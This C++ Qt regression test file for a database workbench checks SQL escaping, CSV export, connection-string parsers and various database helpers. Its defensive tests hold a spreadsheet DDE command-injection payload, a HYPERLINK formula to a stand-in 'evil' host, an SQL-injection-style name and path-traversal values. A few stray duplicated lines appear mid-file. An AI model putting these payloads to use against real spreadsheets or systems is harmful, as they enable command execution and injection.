            item->setText(0, QStringLiteral("conn_%1").arg(i));
            item->setData(0, Qt::UserRole, QStringLiteral("id_%1").arg(i));
            if (i == 25)
                tree.setCurrentItem(item);
        }
        tree.resize(200, 120);
        tree.show();
        const auto anchor = quesail::ui::captureTreeScrollAnchor(tree);
        QCOMPARE(anchor.currentItemKey, QStringLiteral("id_25"));

        tree.clear();
        for (int i = 0; i < 40; ++i) {
            auto* item = new QTreeWidgetItem(&tree);
            item->setText(0, QStringLiteral("conn_%1").arg(i));
            item->setData(0, Qt::UserRole, QStringLiteral("id_%1").arg(i));
        }
        quesail::ui::restoreTreeScrollAnchor(tree, anchor);
        QVERIFY(tree.currentItem() != nullptr);
        QCOMPARE(tree.currentItem()->data(0, Qt::UserRole).toString(), QStringLiteral("id_25"));
    }
}

void WorkbenchRegressionTest::testSprintABBugFixesAndRegressions() {
    // AB1/AB2 SQL quote escaping regressions
    {
        QCOMPARE(quesail::oracleViewSourceFallbackSql(QStringLiteral("o'brien"), QStringLiteral("v'1")),
                 QStringLiteral("SELECT TEXT FROM ALL_VIEWS WHERE OWNER = 'O''BRIEN' AND VIEW_NAME = 'V''1'"));
        QVERIFY(quesail::oceanBaseOracleSourceSql(QStringLiteral("app"), QStringLiteral("p1"), QStringLiteral("INVALID;DROP"))
                    .contains(QStringLiteral("TYPE = 'PROCEDURE'")));
    }

    // AB4 / AB5 / AB7 security & edge-case regressions
    {
        QVERIFY(!quesail::isValidMongoCollectionName(QString()));
        QVERIFY(!quesail::isValidMongoCollectionName(QString::fromLatin1("orders\0bad", 10)));
        QVERIFY(quesail::buildCompositeFkJumpFilterSql({QStringLiteral("a")}, {1, 2}, quesail::DatabaseKind::MySQL).isEmpty());

        const QDateTime dt(QDate(2026, 12, 14), QTime(7, 30, 0), Qt::UTC);
        const QString safeKey = quesail::buildRemoteBackupObjectKey(
            QStringLiteral("/../../etc/backups"), QStringLiteral("../prod"), QStringLiteral("app"), QStringLiteral("sql"), dt);
        QVERIFY(!safeKey.contains(QStringLiteral("..")));
        QVERIFY(!safeKey.startsWith(QLatin1Char('/')));
    }
}

void WorkbenchRegressionTest::testSprintACFeatures() {
    // AC1 (primary-mirror#16484): Spreadsheet formula injection protection in CSV export
    {
        QCOMPARE(quesail::escapeSpreadsheetFormulaCell(QStringLiteral("=SUM(A1:A2)")), QStringLiteral("'=SUM(A1:A2)"));
        QCOMPARE(quesail::escapeSpreadsheetFormulaCell(QStringLiteral("+cmd|' /C calc'!A0")), QStringLiteral("'+cmd|' /C calc'!A0"));
        QCOMPARE(quesail::escapeSpreadsheetFormulaCell(QStringLiteral("-42.5")), QStringLiteral("-42.5"));

        quesail::QueryResult res;
        res.columns = {QStringLiteral("formula"), QStringLiteral("balance")};
        res.rows = {{QStringLiteral("=HYPERLINK(\"http://evil\")"), QStringLiteral("-123.45")}};
        quesail::ExportOptions opts;
        opts.escapeSpreadsheetFormulas = true;
        const QString csv = QString::fromUtf8(quesail::exportResult(
            res, quesail::ResultExportFormat::Csv, quesail::DatabaseKind::MySQL, {}, opts));
        QVERIFY(csv.contains(QStringLiteral("'=HYPERLINK")));
        QVERIFY(csv.contains(QStringLiteral("-123.45")));
    }

    // AC2 (primary-mirror#16482): Relax NOT NULL on text columns when migrating SQL Server/MySQL to Oracle
    {
        quesail::TableDefinition tbl;
        quesail::TableColumn pkCol, strCol, numCol;
        pkCol.name = QStringLiteral("id"); pkCol.type = QStringLiteral("VARCHAR(32)"); pkCol.nullable = false; pkCol.primaryKey = 1;
        strCol.name = QStringLiteral("remark"); strCol.type = QStringLiteral("NVARCHAR(200)"); strCol.nullable = false;
        numCol.name = QStringLiteral("amount"); numCol.type = QStringLiteral("DECIMAL(10,2)"); numCol.nullable = false;
        tbl.columns << pkCol << strCol << numCol;

        QStringList relaxed;
        const quesail::TableDefinition oraTbl = quesail::relaxTextNotNullForOracle(tbl, &relaxed);
        QVERIFY(!oraTbl.columns.at(0).nullable); // PK stays NOT NULL
        QVERIFY(oraTbl.columns.at(1).nullable);  // text relaxed
        QVERIFY(!oraTbl.columns.at(2).nullable); // numeric stays NOT NULL
        QCOMPARE(relaxed, (QStringList{QStringLiteral("remark")}));
    }

    // AC3 (primary-mirror#16456): obclient CLI command parser
    {
        QString err;
        const auto parsed = quesail::parseObClientCommand(
            QStringLiteral("obclient -h10.0.0.5 -P2883 -uroot@tenant1#obcluster -pMySecret -Dshop_db --ssl-mode=REQUIRED"),
            &err);
        QVERIFY2(parsed.has_value(), qPrintable(err));
        QCOMPARE(parsed->driver, quesail::DatabaseKind::OceanBase);
        QCOMPARE(parsed->host, QStringLiteral("10.0.0.5"));
        QCOMPARE(parsed->port, 2883);
        QCOMPARE(parsed->user, QStringLiteral("root@tenant1#obcluster"));
        QCOMPARE(parsed->database, QStringLiteral("shop_db"));
        QVERIFY(parsed->tls);
        QVERIFY(parsed->password.isEmpty());
    }

    // AC4 (primary-mirror#16442): Inline pasted SSH private key validator & normalizer
    {
        QString norm;
        const QString rawKey = QStringLiteral(
            "\r\n-----BEGIN OPENSSH PRIVATE KEY-----\r\n"
            "b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQ==\r\n"
            "-----END OPENSSH PRIVATE KEY-----\r\n\r\n");
        const auto diag = quesail::validateInlineSshPrivateKeyText(rawKey, false, &norm);
        QCOMPARE(diag.code, quesail::SshKeyDiagnosticCode::Ok);
        QVERIFY(diag.usable);
        QVERIFY(!norm.contains(QLatin1Char('\r')));
        QVERIFY(norm.endsWith(QLatin1Char('\n')));
    }

    // AC5 (primary-mirror#16431): Kafka topic config parser & validator
    {
        QString err;
        const auto cfgs = quesail::parseAndValidateKafkaTopicConfigs(
            QStringLiteral("# comment\nretention.ms=604800000\ncleanup.policy=compact\ncompression.type=zstd\n"), &err);
        QVERIFY2(err.isEmpty(), qPrintable(err));
        QCOMPARE(cfgs.value(QStringLiteral("retention.ms")), QStringLiteral("604800000"));
        QCOMPARE(cfgs.value(QStringLiteral("cleanup.policy")), QStringLiteral("compact"));
    }

    // AC6 (primary-mirror#16532 + #16569): MongoDB URI parser & Navicat 17 .ncx MongoDB import
    {
        const auto cfg = quesail::parseMongoConnectionUri(
            QStringLiteral("mongodb+srv://alice:Secret123@n1.example.net,n2.example.net/orders?replicaSet=rs0&authSource=admin"));
        QVERIFY2(cfg.error.isEmpty(), qPrintable(cfg.error));
        QVERIFY(cfg.srv);
        QVERIFY(cfg.tls);
        QVERIFY(cfg.hadEmbeddedPassword);
        QCOMPARE(cfg.username, QStringLiteral("alice"));
        QCOMPARE(cfg.database, QStringLiteral("orders"));
        QCOMPARE(cfg.replicaSet, QStringLiteral("rs0"));
        QCOMPARE(cfg.authSource, QStringLiteral("admin"));
        QCOMPARE(cfg.hosts.size(), 2);

        const QByteArray ncx =
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            "<Connections>\n"
            "  <Connection ConnType=\"MongoDB\" ConnectionName=\"ProdMongo\" "
            "Uri=\"mongodb://dev:pw@mongo1.internal:27018,mongo2.internal:27018/app?replicaSet=rsMain&amp;authSource=admin\" />\n"
            "</Connections>\n";
        quesail::WorkspaceProfiles existing;
        const auto plan = quesail::parseThirdPartyConnections(ncx, QStringLiteral("navicat.ncx"), existing, quesail::ThirdPartyClientKind::Navicat);
        QCOMPARE(plan.items.size(), 1);
        const auto &prof = plan.items.first().profile;
        QCOMPARE(prof.driver, quesail::DatabaseKind::MongoDb);
        QCOMPARE(prof.host, QStringLiteral("mongo1.internal"));
        QCOMPARE(prof.port, 27018);
        QCOMPARE(prof.database, QStringLiteral("app"));
        QVERIFY(prof.advanced.extraOptions.contains(QStringLiteral("replicaSet=rsMain")));
        QVERIFY(prof.advanced.extraOptions.contains(QStringLiteral("authSource=admin")));
        QVERIFY(prof.password.isEmpty());
    }

    // AC7 (primary-mirror#16598): Redis Cluster multi-node aggregate SCAN cursor tracker
    {
        quesail::RedisClusterScanCursor cur = quesail::decodeRedisClusterScanCursor(QStringLiteral("0"));
        cur = quesail::advanceRedisClusterScanCursor(cur, QByteArrayLiteral("42"), 3);
        QCOMPARE(cur.nodeIndex, 0);
        QCOMPARE(cur.nodeCursor, QByteArrayLiteral("42"));
        QVERIFY(!cur.completed);
        QCOMPARE(quesail::encodeRedisClusterScanCursor(cur), QStringLiteral("0:42"));

        cur = quesail::advanceRedisClusterScanCursor(cur, QByteArrayLiteral("0"), 3);
        QCOMPARE(cur.nodeIndex, 1);
        QCOMPARE(cur.nodeCursor, QByteArrayLiteral("0"));
        QVERIFY(!cur.completed);

        cur = quesail::advanceRedisClusterScanCursor({2, QByteArrayLiteral("99"), false}, QByteArrayLiteral("0"), 3);
        QVERIFY(cur.completed);
        QCOMPARE(quesail::encodeRedisClusterScanCursor(cur), QStringLiteral("0"));
    }

    // AC8 (primary-mirror#16601): Db2 LUW user functions catalog SQL
    {
        const QString sql = quesail::db2UserFunctionsCatalogSql(QStringLiteral("APP_SCHEMA"));
        QVERIFY(sql.contains(QStringLiteral("SYSCAT.ROUTINES")));
        QVERIFY(sql.contains(QStringLiteral("ROUTINETYPE = 'F'")));
        QVERIFY(sql.contains(QStringLiteral("ROUTINESCHEMA = 'APP_SCHEMA'")));
    }

    // AC9 (primary-mirror#16421): Neo4j relationship preview Cypher helper
    {
        QVERIFY(quesail::cypherReturnsOnlyNodesHint(QStringLiteral("MATCH (n:User) RETURN n LIMIT 25")));
        QVERIFY(!quesail::cypherReturnsOnlyNodesHint(QStringLiteral("MATCH (n)-[r]->(m) RETURN n, r, m")));
        const QString graphCypher = quesail::buildNeo4jGraphPreviewCypher(QStringLiteral("Person"), 50);
        QVERIFY(graphCypher.contains(QStringLiteral("OPTIONAL MATCH (n)-[r]-(m) RETURN n, r, m LIMIT 50")));
    }

    // AC10 (primary-mirror#16602): Unknown database recovery error matcher
    {
        QString dbName;
        QVERIFY(quesail::isUnknownDatabaseError(QStringLiteral("ERROR 1049 (42000): Unknown database 'legacy_db'"), &dbName));
        QCOMPARE(dbName, QStringLiteral("legacy_db"));
        QVERIFY(quesail::isUnknownDatabaseError(QStringLiteral("FATAL: database \"shop_v2\" does not exist"), &dbName));
        QCOMPARE(dbName, QStringLiteral("shop_v2"));
    }
}

void WorkbenchRegressionTest::testSprintACBugFixesAndRegressions() {
    // AC3 & AC4 & AC5 regressions: invalid CLI/keys/Kafka config rejected cleanly
    {
        QString err;
        QVERIFY(!quesail::parseObClientCommand(QStringLiteral("obclient -P2881 -uroot"), &err).has_value());
        QVERIFY(!err.isEmpty());

        const auto obOra = quesail::parseObClientCommand(QStringLiteral("obclient -h127.0.0.1 -uUSER@oracle"), &err);
        QVERIFY(obOra.has_value());
        QCOMPARE(obOra->driver, quesail::DatabaseKind::OceanBaseOracle);

        QCOMPARE(quesail::validateInlineSshPrivateKeyText(QStringLiteral("PuTTY-User-Key-File-2: ssh-rsa")).code,
                 quesail::SshKeyDiagnosticCode::PuttyPpkUnsupported);
        QCOMPARE(quesail::validateInlineSshPrivateKeyText(
                     QStringLiteral("-----BEGIN ENCRYPTED PRIVATE KEY-----\nABC\n-----END ENCRYPTED PRIVATE KEY-----"), false).code,
                 quesail::SshKeyDiagnosticCode::PassphraseRequired);

        QString kErr;
        QVERIFY(quesail::parseAndValidateKafkaTopicConfigs(QStringLiteral("segment.bytes=128"), &kErr).isEmpty());
        QVERIFY(!kErr.isEmpty());
        QVERIFY(quesail::parseAndValidateKafkaTopicConfigs(QStringLiteral("compression.type=brotli"), &kErr).isEmpty());
        QVERIFY(!kErr.isEmpty());
    }

    // AC7 & AC10 regressions
    {
        QVERIFY(quesail::advanceRedisClusterScanCursor({0, QByteArrayLiteral("0"), false}, QByteArrayLiteral("0"), 0).completed);
        QString missing;
        QVERIFY(!quesail::isUnknownDatabaseError(QStringLiteral("Access denied for user 'root'"), &missing));
        QVERIFY(missing.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintADFeatures() {
    // AD1 (primary-mirror#16539): Oracle DBMS_OUTPUT enable & fetch PL/SQL builders
    {
        QCOMPARE(quesail::oracleDbmsOutputEnableSql(500000),
                 QStringLiteral("BEGIN DBMS_OUTPUT.ENABLE(500000); END;"));
        const QString fetchSql = quesail::oracleDbmsOutputFetchSql(100);
        QVERIFY(fetchSql.contains(QStringLiteral("DBMS_OUTPUT.GET_LINE")));
        QVERIFY(fetchSql.contains(QStringLiteral("WHILE l_count < 100 LOOP")));
    }

    // AD2 (primary-mirror#16499): Password expiry detection & redacted change password SQL preview
    {
        QVERIFY(quesail::isAccountPasswordExpiredError(quesail::DatabaseKind::Oracle,
                                                       QStringLiteral("ORA-28001: the password has expired")));
        QVERIFY(quesail::isAccountPasswordExpiredError(quesail::DatabaseKind::MySQL,
                                                       QStringLiteral("ERROR 1820 (HY000): You must reset your password")));
        QCOMPARE(quesail::buildPasswordChangePreviewSql(quesail::DatabaseKind::MySQL, QStringLiteral("alice"), QStringLiteral("localhost")),
                 QStringLiteral("ALTER USER 'alice'@'localhost' IDENTIFIED BY '<new_password>';"));
        QCOMPARE(quesail::buildPasswordChangePreviewSql(quesail::DatabaseKind::PostgreSQL, QStringLiteral("alice")),
                 QStringLiteral("ALTER USER \"alice\" WITH PASSWORD '<new_password>';"));
        QCOMPARE(quesail::buildPasswordChangePreviewSql(quesail::DatabaseKind::SQLServer, QStringLiteral("alice")),
                 QStringLiteral("ALTER LOGIN [alice] WITH PASSWORD = N'<new_password>';"));
    }

    // AD3 (primary-mirror#15894 + #16428): MongoDB form auth query builder
    {
        quesail::MongoFormAuthOptions opts;
        opts.authSource = QStringLiteral("app_auth");
        opts.authMechanism = QStringLiteral("scram-sha-256");
        opts.replicaSet = QStringLiteral("rs0");
        opts.tls = true;
        const QString qs = quesail::buildMongoAuthQueryString(opts);
        QVERIFY(qs.contains(QStringLiteral("authSource=app_auth")));
        QVERIFY(qs.contains(QStringLiteral("authMechanism=SCRAM-SHA-256")));
        QVERIFY(qs.contains(QStringLiteral("replicaSet=rs0")));
        QVERIFY(qs.contains(QStringLiteral("tls=true")));
    }

    // AD4 (primary-mirror#16084): Kafka message preview time-range filter
    {
        quesail::KafkaTimeWindow win{1000LL, 5000LL};
        QString err;
        QVERIFY(quesail::validateKafkaTimeWindow(win, &err));
        QVERIFY(quesail::kafkaTimestampInWindow(1000LL, win));
        QVERIFY(quesail::kafkaTimestampInWindow(3500LL, win));
        QVERIFY(!quesail::kafkaTimestampInWindow(999LL, win));
        QVERIFY(!quesail::kafkaTimestampInWindow(5001LL, win));
    }

    // AD5 (primary-mirror#16289): Computed / generated column DDL clauses
    {
        QCOMPARE(quesail::formatGeneratedColumnClause(quesail::DatabaseKind::MySQL, QStringLiteral("price * qty"),
                                                      quesail::GeneratedColumnStorage::Virtual),
                 QStringLiteral("GENERATED ALWAYS AS (price * qty) VIRTUAL"));
        QCOMPARE(quesail::formatGeneratedColumnClause(quesail::DatabaseKind::PostgreSQL, QStringLiteral("price * qty"),
                                                      quesail::GeneratedColumnStorage::Virtual),
                 QStringLiteral("GENERATED ALWAYS AS (price * qty) STORED"));
        QCOMPARE(quesail::formatGeneratedColumnClause(quesail::DatabaseKind::SQLServer, QStringLiteral("price * qty"),
                                                      quesail::GeneratedColumnStorage::Stored),
                 QStringLiteral("AS (price * qty) PERSISTED"));
    }

    // AD6 (primary-mirror#16277): LocalStore integrity quick check & corrupt-DB quarantine recovery
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString validDb = dir.filePath(QStringLiteral("valid.sqlite"));
        {
            quesail::LocalStore store(validDb);
            store.putDocument(QStringLiteral("cfg"), QByteArrayLiteral("{\"v\":1}"));
        }
        const auto okReport = quesail::checkLocalStoreIntegrity(validDb);
        QVERIFY(okReport.exists);
        QVERIFY(okReport.healthy);

        const QString badDb = dir.filePath(QStringLiteral("broken.sqlite"));
        {
            QFile f(badDb);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("not a valid sqlite database image at all");
            QFile wal(badDb + QStringLiteral("-wal"));
            QVERIFY(wal.open(QIODevice::WriteOnly));
            wal.write("orphan wal");
        }
        const QString moved = quesail::quarantineCorruptLocalStore(badDb, QStringLiteral("teststamp"));
        QVERIFY(!moved.isEmpty());
        QVERIFY(!QFileInfo::exists(badDb));
        QVERIFY(QFileInfo::exists(moved));
        QVERIFY(QFileInfo::exists(badDb + QStringLiteral("-wal.corrupt.teststamp")));
    }

    // AD7 (primary-mirror#16160): Informix / GBase 8s 3-part db:owner.table parser & formatter
    {
        const auto ref = quesail::parseInformixQualifiedRef(QStringLiteral("sales_db:informix.orders"));
        QCOMPARE(ref.database, QStringLiteral("sales_db"));
        QCOMPARE(ref.owner, QStringLiteral("informix"));
        QCOMPARE(ref.object, QStringLiteral("orders"));
        QCOMPARE(quesail::formatInformixQualifiedRef(ref), QStringLiteral("sales_db:informix.orders"));
    }

    // AD8 (primary-mirror#16152): MySQL low-MDL batched columns introspection queries
    {
        const QStringList tables{QStringLiteral("t1"), QStringLiteral("t2"), QStringLiteral("t3"),
                                 QStringLiteral("t4"), QStringLiteral("t5"), QStringLiteral("t2")};
        const QStringList batches = quesail::buildMySqlBatchedColumnsIntrospectionSql(
            QStringLiteral("shop"), tables, 2);
        QCOMPARE(batches.size(), 3);
        QVERIFY(batches.first().contains(QStringLiteral("TABLE_NAME IN ('t1', 't2')")));
        QVERIFY(batches.last().contains(QStringLiteral("TABLE_NAME IN ('t5')")));
    }

    // AD9 (primary-mirror#15818): Revert saved row UPDATE SQL generator
    {
        quesail::TableDefinition schema;
        schema.node.schema = QStringLiteral("public");
        schema.node.object = QStringLiteral("accounts");
        quesail::TableColumn pkCol, balCol, noteCol;
        pkCol.name = QStringLiteral("id"); pkCol.type = QStringLiteral("bigint"); pkCol.primaryKey = 1;
        balCol.name = QStringLiteral("balance"); balCol.type = QStringLiteral("integer");
        noteCol.name = QStringLiteral("note"); noteCol.type = QStringLiteral("text");
        schema.columns << pkCol << balCol << noteCol;

        quesail::DataRowChange saved;
        saved.state = quesail::DataRowState::Modified;
        saved.original = {QVariant(10), QVariant(500), QVariant(QStringLiteral("init"))};
        saved.values = {QVariant(10), QVariant(999), QVariant(QStringLiteral("edited"))};
        saved.touched = {1, 2};

        const QString revertSql = quesail::buildRevertRowUpdateSql(quesail::DatabaseKind::PostgreSQL, schema, saved);
        QCOMPARE(revertSql, QStringLiteral("UPDATE \"public\".\"accounts\" SET \"balance\" = 500, \"note\" = 'init' WHERE \"id\" = 10"));
    }

    // AD10 (primary-mirror#16138): Default charset & collation resolver by engine version
    {
        const auto m8 = quesail::defaultCharsetAndCollationForVersion(
            quesail::DatabaseKind::MySQL, quesail::DatabaseVersion::MySQL8_0);
        QCOMPARE(m8.charset, QStringLiteral("utf8mb4"));
        QCOMPARE(m8.collation, QStringLiteral("utf8mb4_0900_ai_ci"));

        const auto m57 = quesail::defaultCharsetAndCollationForVersion(
            quesail::DatabaseKind::MySQL, quesail::DatabaseVersion::MySQL5_7);
        QCOMPARE(m57.collation, QStringLiteral("utf8mb4_general_ci"));

        const auto pg = quesail::defaultCharsetAndCollationForVersion(quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(pg.charset, QStringLiteral("UTF8"));
    }
}

void WorkbenchRegressionTest::testSprintADBugFixesAndRegressions() {
    // AD4 & AD6 & AD9 regressions
    {
        QString err;
        QVERIFY(!quesail::validateKafkaTimeWindow({5000LL, 1000LL}, &err));
        QVERIFY(!err.isEmpty());
        QVERIFY(!quesail::validateKafkaTimeWindow({-5LL, 100LL}, &err));

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString corruptPath = dir.filePath(QStringLiteral("corrupt.sqlite"));
        {
            QFile f(corruptPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("garbage bytes not sqlite");
        }
        const auto badReport = quesail::checkLocalStoreIntegrity(corruptPath);
        QVERIFY(badReport.exists);
        QVERIFY(!badReport.healthy);

        quesail::TableDefinition noPkSchema;
        noPkSchema.node.object = QStringLiteral("logs");
        quesail::TableColumn c1;
        c1.name = QStringLiteral("msg"); c1.type = QStringLiteral("text");
        noPkSchema.columns << c1;
        quesail::DataRowChange chg;
        chg.state = quesail::DataRowState::Modified;
        chg.original = {QStringLiteral("old")};
        chg.values = {QStringLiteral("new")};
        chg.touched = {0};
        QVERIFY(quesail::buildRevertRowUpdateSql(quesail::DatabaseKind::MySQL, noPkSchema, chg).isEmpty());
    }
}

        QVERIFY(quesail::buildRevertRowUpdateSql(quesail::DatabaseKind::MySQL, noPkSchema, chg).isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintAEFeatures() {
    // AE1: Select latest ReleaseManifest per UpdateChannel
    {
        quesail::ReleaseManifest m1;
        m1.version = QStringLiteral("0.58.9");
        m1.channel = quesail::UpdateChannel::Stable;
        quesail::ReleaseManifest m2;
        m2.version = QStringLiteral("0.59.10");
        m2.channel = quesail::UpdateChannel::Stable;
        quesail::ReleaseManifest m3;
        m3.version = QStringLiteral("0.60.0-beta.1");
        m3.channel = quesail::UpdateChannel::Beta;
        const auto latestStable = quesail::selectLatestReleaseManifest({m1, m2, m3}, quesail::UpdateChannel::Stable);
        QVERIFY(latestStable.has_value());
        QCOMPARE(latestStable->version, QStringLiteral("0.59.10"));
        const auto latestBeta = quesail::selectLatestReleaseManifest({m1, m2, m3}, quesail::UpdateChannel::Beta);
        QVERIFY(latestBeta.has_value());
        QCOMPARE(latestBeta->version, QStringLiteral("0.60.0-beta.1"));
    }

    // AE2: Auto-increment / sequence current value query SQL across dialects
    {
        quesail::CatalogNode mysqlNode;
        mysqlNode.database = QStringLiteral("app_db");
        mysqlNode.object = QStringLiteral("orders");
        const QString mySql = quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::MySQL, mysqlNode);
        QVERIFY(mySql.contains(QStringLiteral("information_schema.TABLES")));
        QVERIFY(mySql.contains(QStringLiteral("'app_db'")));
        QVERIFY(mySql.contains(QStringLiteral("'orders'")));

        quesail::CatalogNode pgNode;
        pgNode.schema = QStringLiteral("billing");
        pgNode.object = QStringLiteral("invoices");
        const QString pgSql = quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::PostgreSQL, pgNode);
        QVERIFY(pgSql.contains(QStringLiteral("pg_get_serial_sequence('billing.invoices'")));

        QCOMPARE(quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::SQLite, mysqlNode),
                 QStringLiteral("SELECT seq FROM sqlite_sequence WHERE name = 'orders'"));
    }

    // AE3: Filtered table export subset including FK parents/children in safe topological order
    {
        quesail::TableDefinition users;
        users.node.object = QStringLiteral("users");
        quesail::TableDefinition orders;
        orders.node.object = QStringLiteral("orders");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.referenceTable = QStringLiteral("users");
        orders.objects << fk;
        quesail::TableDefinition unrelated;
        unrelated.node.object = QStringLiteral("audit_log");

        const QVector<quesail::TableDefinition> all{orders, unrelated, users};
        const auto subset = quesail::selectTablesForExport(all, {QStringLiteral("orders")}, true, false);
        QCOMPARE(subset.orderedIndices.size(), 2);
        QCOMPARE(all.at(subset.orderedIndices.at(0)).node.object, QStringLiteral("users"));
        QCOMPARE(all.at(subset.orderedIndices.at(1)).node.object, QStringLiteral("orders"));
    }

    // AE4: Effective connection pool max sessions cap
    {
        quesail::ConnectionProfile pgProfile;
        pgProfile.driver = quesail::DatabaseKind::PostgreSQL;
        pgProfile.advanced.maxSessions = 0;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(pgProfile), 8);
        pgProfile.advanced.maxSessions = 16;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(pgProfile, 32), 16);

        quesail::ConnectionProfile sqliteProfile;
        sqliteProfile.driver = quesail::DatabaseKind::SQLite;
        sqliteProfile.advanced.maxSessions = 12;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(sqliteProfile), 1);
    }

    // AE5: HTTP tunnel timeout bounded in milliseconds
    {
        quesail::ConnectionProfile httpProfile;
        httpProfile.advanced.readTimeout = 0;
        QCOMPARE(quesail::effectiveHttpTunnelTimeoutMs(httpProfile), 300000);
        httpProfile.advanced.readTimeout = 45;
        QCOMPARE(quesail::effectiveHttpTunnelTimeoutMs(httpProfile), 45000);
    }

    // AE6: Multi-result concise tab title formatting
    {
        quesail::QueryResult res;
        res.columns << QStringLiteral("id") << QStringLiteral("name");
        res.rows << QVector<QVariant>{1, QStringLiteral("a")} << QVector<QVariant>{2, QStringLiteral("b")};
        res.title = QStringLiteral("users");
        QCOMPARE(quesail::formatMultiResultTabTitle(0, res), QStringLiteral("[1] users (2 rows)"));

        quesail::QueryResult errRes;
        errRes.error = QStringLiteral("syntax error");
        QCOMPARE(quesail::formatMultiResultTabTitle(1, errRes), QStringLiteral("[2] Error"));
    }

    // AE7: PostgreSQL view CREATE OR REPLACE vs DROP+CREATE compatibility
    {
        const auto compatible = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v_users AS SELECT id, name FROM users"),
            QStringLiteral("CREATE VIEW v_users AS SELECT id, name, email FROM users"));
        QVERIFY(compatible.compatibleWithCreateOrReplace);
        QVERIFY(!compatible.requiresDropAndRecreate);

        const auto renameBreaking = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v_users AS SELECT id, name FROM users"),
            QStringLiteral("CREATE VIEW v_users AS SELECT id, full_name FROM users"));
        QVERIFY(!renameBreaking.compatibleWithCreateOrReplace);
        QVERIFY(renameBreaking.requiresDropAndRecreate);
        QCOMPARE(renameBreaking.removedOrRenamedColumns.size(), 1);
    }

    // AE8 & AE9: ResultViewStateSnapshot round-trip & trailing column width helper
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns << QStringLiteral("id") << QStringLiteral("name");
        qr.rows << QVector<QVariant>{2, QStringLiteral("beta")}
                << QVector<QVariant>{1, QStringLiteral("alpha")};
        model.setResult(qr);
        model.setFilter(ResultModel::Filter{1, ResultModel::FilterOperator::Contains, QStringLiteral("alp")});
        model.setSortColumn(0, Qt::AscendingOrder, false);

        QTableView grid;
        grid.setModel(&model);
        grid.setCurrentIndex(model.index(0, 1));

        const auto snap = quesail::ui::captureResultViewState(model, grid);
        QVERIFY(snap.filter.has_value());
        QCOMPARE(snap.sortColumns.size(), 1);
        QCOMPARE(snap.currentColumn, 1);

        ResultModel restoredModel;
        restoredModel.setResult(qr);
        QTableView restoredGrid;
        restoredGrid.setModel(&restoredModel);
        quesail::ui::restoreResultViewState(restoredModel, restoredGrid, snap);
        QVERIFY(restoredModel.filter().has_value());
        QCOMPARE(restoredModel.rowCount(), 1);
        QCOMPARE(restoredModel.sortColumns().size(), 1);
        QCOMPARE(restoredGrid.currentIndex().column(), 1);

        QCOMPARE(quesail::ui::computeTrailingColumnExtraWidth(80, 110, 24, 120), 54);
    }

    // AE10: Qualified preview table name across dialects
    {
        quesail::CatalogNode sqlSrv;
        sqlSrv.schema = QStringLiteral("dbo");
        sqlSrv.object = QStringLiteral("Order Items");
        QCOMPARE(quesail::formatQualifiedPreviewTableName(quesail::DatabaseKind::SQLServer, sqlSrv),
                 QStringLiteral("[dbo].[Order Items]"));

        quesail::CatalogNode pg;
        pg.schema = QStringLiteral("analytics");
        pg.object = QStringLiteral("events");
        QCOMPARE(quesail::formatQualifiedPreviewTableName(quesail::DatabaseKind::PostgreSQL, pg),
                 QStringLiteral("\"analytics\".\"events\""));
    }
}

void WorkbenchRegressionTest::testSprintAEBugFixesAndRegressions() {
    // Regression AE1: Empty manifests / unmatched channel returns nullopt
    {
        quesail::ReleaseManifest stable;
        stable.version = QStringLiteral("1.0.0");
        stable.channel = quesail::UpdateChannel::Stable;
        QVERIFY(!quesail::selectLatestReleaseManifest({stable}, quesail::UpdateChannel::Beta).has_value());
        QVERIFY(!quesail::selectLatestReleaseManifest({}, quesail::UpdateChannel::Stable).has_value());
    }

    // Regression AE2 & AE10: Empty table object yields empty SQL / qualified name
    {
        quesail::CatalogNode emptyNode;
        emptyNode.schema = QStringLiteral("public");
        QVERIFY(quesail::autoIncrementValueQuerySql(quesail::DatabaseKind::MySQL, emptyNode).isEmpty());
        QVERIFY(quesail::formatQualifiedPreviewTableName(quesail::DatabaseKind::PostgreSQL, emptyNode).isEmpty());
    }

    // Regression AE3: Unknown root table returns empty subset cleanly
    {
        quesail::TableDefinition t;
        t.node.object = QStringLiteral("users");
        const auto res = quesail::selectTablesForExport({t}, {QStringLiteral("missing_table")});
        QVERIFY(res.orderedIndices.isEmpty());
    }

    // Regression AE4 & AE5: Oversized caps & negative timeouts clamp safely
    {
        quesail::ConnectionProfile p;
        p.driver = quesail::DatabaseKind::MySQL;
        p.advanced.maxSessions = 9999;
        QCOMPARE(quesail::effectiveConnectionMaxSessions(p, 24), 24);
        p.advanced.readTimeout = 999999;
        QCOMPARE(quesail::effectiveHttpTunnelTimeoutMs(p, 300, 600), 600000);
    }

    // Regression AE6: Very long tab title is truncated inside maxLabelChars
    {
        quesail::QueryResult res;
        res.title = QString(80, QLatin1Char('x'));
        res.columns << QStringLiteral("c");
        const QString title = quesail::formatMultiResultTabTitle(2, res, 24);
        QCOMPARE(title.size(), 24);
        QVERIFY(title.endsWith(QStringLiteral("...")));
    }

    // Regression AE7: Dropping a column in PG view triggers DROP+CREATE warning; SELECT * stays safe
    {
        const auto dropped = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v AS SELECT a, b FROM t"),
            QStringLiteral("CREATE VIEW v AS SELECT a FROM t"));
        QVERIFY(!dropped.compatibleWithCreateOrReplace);
        QVERIFY(dropped.requiresDropAndRecreate);

        const auto starView = quesail::analyzePostgresViewReplacement(
            QStringLiteral("CREATE VIEW v AS SELECT * FROM t"),
